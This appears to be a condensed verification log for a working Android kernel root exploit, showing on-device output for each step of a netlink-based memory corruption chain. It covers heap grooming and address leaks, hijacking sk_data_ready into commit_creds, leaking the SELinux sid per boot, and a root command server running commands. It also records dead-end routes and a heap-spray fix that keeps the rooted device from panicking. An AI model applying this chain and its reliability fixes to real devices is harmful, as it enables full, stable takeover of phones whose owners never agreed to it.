# Verification log (condensed)

Each line of the chain, with the on-device evidence that proved it. Full run logs live
with the device artifacts (`exploit.prog`, run `.out` files, dropbox kernel dumps).

## 1. Primitive and geometry
```
[*] all 8446 siblings created / group ready (8447 events)
[*] counter = 0x76fcc (need 0x76f68)      <- calibrated OOB increment value
[*] fresh batch: leaked 704/800 fresh sock addrs
[probe] HIT fd=2475 portid=0x100000 max=0x100000 nz=1
[*] attempt 0: victim fd=2475 V=0xffffffc02070c800 f=0xffffffc02070c3c0
```

## 2. Arming and synchronous dispatch (ACK path)
```
[*] armed sk_data_ready counter = 0x76fcc
attempt 0: post-trigger recv=52 errno=0    <- the ACK WAS queued on the victim:
                                             netlink_ack -> netlink_unicast ->
                                             sk_data_ready(victim) ran IN OUR SYSCALL
attempt 0: self send=32 errno=0
```

## 3. commit_creds installs root on our task
Watcher (a shell-uid child polling /proc/<parent>): `wchan open err=13 (rooted/unreadable)`
— the parent's /proc flipped to EACCES, i.e. the parent had root creds that second.

Kernel-side confirmation (dropbox, an earlier variant run in the wrong context):
```
pc : commit_creds+0x19c/0x2a8   x21: ffffffc076a1b3c0 (= our payload f)
Call trace: ... <- __sk_destruct <- __sk_free <- sk_free <- netlink_sock_destruct_work
```

## 4. The task survives to user space (the recycling fix)
```
===M (selfmark)
S          <- trigger syscall returned
R          <- uid==0 live
F1         <- setuid(1) EPERM (recycled caps, expected)
C0         <- setuid(0) returned 0: REAL cred_jar cred now installed
[*] ROOT self: uid=-64 euid=0 -> exec root command server
ready FD1_CHANNEL
```
(The `-64` real-uid is the recycled field; euid=0 is what the kernel uses.)

## 5. The sid is per-boot — SID_AUTO
```
boot A: [*] leaked shell sid = 720      (719 on the same build = stats_service!)
boot B: SID_AUTO leaked own shell sid=722
```
A hardcoded sid silently lands the cred in the wrong domain; the final build leaks its
own at startup. Wrong-domain symptom (before the fix):
```
avc: denied { setuid } capability=7 comm="ekh" scontext=u:object_r:stats_service:s0
avc: denied { use } path="/data/local/tmp/exploit.prog" ... tclass=fd
```

## 6. Root shell executing commands (final build, SID_AUTO)
```
$ ps -A | grep -E "^root.*sh$"
root  2986  1  16844  2328 S sh          <- the exec'd root command server
$ echo "id; getenforce" > /data/local/tmp/rcmd
$ tail -4 run.out
===CMD===
uid=0(root) gid=0(root) euid=0(root) groups=0(root) context=u:r:shell:s0
Enforcing
===END===
```

## Negative results that shaped the design (kept so they are not retried)
* eret/ROP exit: blocked by `ret_to_user`'s x28 read and `sp_el0` clobber (measured).
* close trigger: chain fires in RCU softirq on swapper -> fatal-in-interrupt panic.
* bcast/uni triggers to another socket: EPERM (`NL_CFG_F_NONROOT_SEND` unset).
* NETLINK_USERSOCK: socket() denied by SELinux for the shell domain.
* portid-mark probe: breaks `netlink_getsockbyportid()` -> ACK undeliverable.
* 4096-class payload: can never reclaim the freed 2048 values slot -> wmem-gate abort.
* "sub x0,#N; b commit_creds" gadget: 27 direct call sites in the real kernel ELF,
  none with a usable sub — the route is closed (scan: tools described in DESIGN.md).
* Interior `kfree(f)` is data-structure-safe (sim-verified 8 subsequent kmalloc(2048));
  the damage is the slot being *recycled and rewritten*, addressed by the stable tsec
  + immediate conversion.

## 7. The "delayed reboot minutes after a successful root" (root-caused, fixed)

A kernel panic 880 s into the boot, minutes after the root session was up:

```
Process BackgroundDexOp (pid 13755)
pc : __kmalloc+0x1c0/0x380
Call trace: __kmalloc <- crypto_create_tfm <- ... <- fscrypt_prepare_key
            <- ext4_file_open <- do_sys_open (openat)
[880.014196] Kernel panic - not syncing: Fatal exception
```

Cause: the chain's final `kfree(f)` leaves the interior entry `f` in the
kmalloc-2048 freelist. Until something allocates it, the box is fine; the dexopt
thread's crypto allocation took the entry, read payload bytes as the next-freepointer
and the oops escalated to a panic. Timing-dependent collateral, not a logic bug.

Fix (HEAL_SPRAY): after the setuid conversion succeeds, the exploit sprays 384
pinned 2048-class buffers into its drain socket's rcvbuf so OUR allocations walk
the freelist past the poisoned entry; the buffer landing on `f` is never touched
by anyone, closing the window.
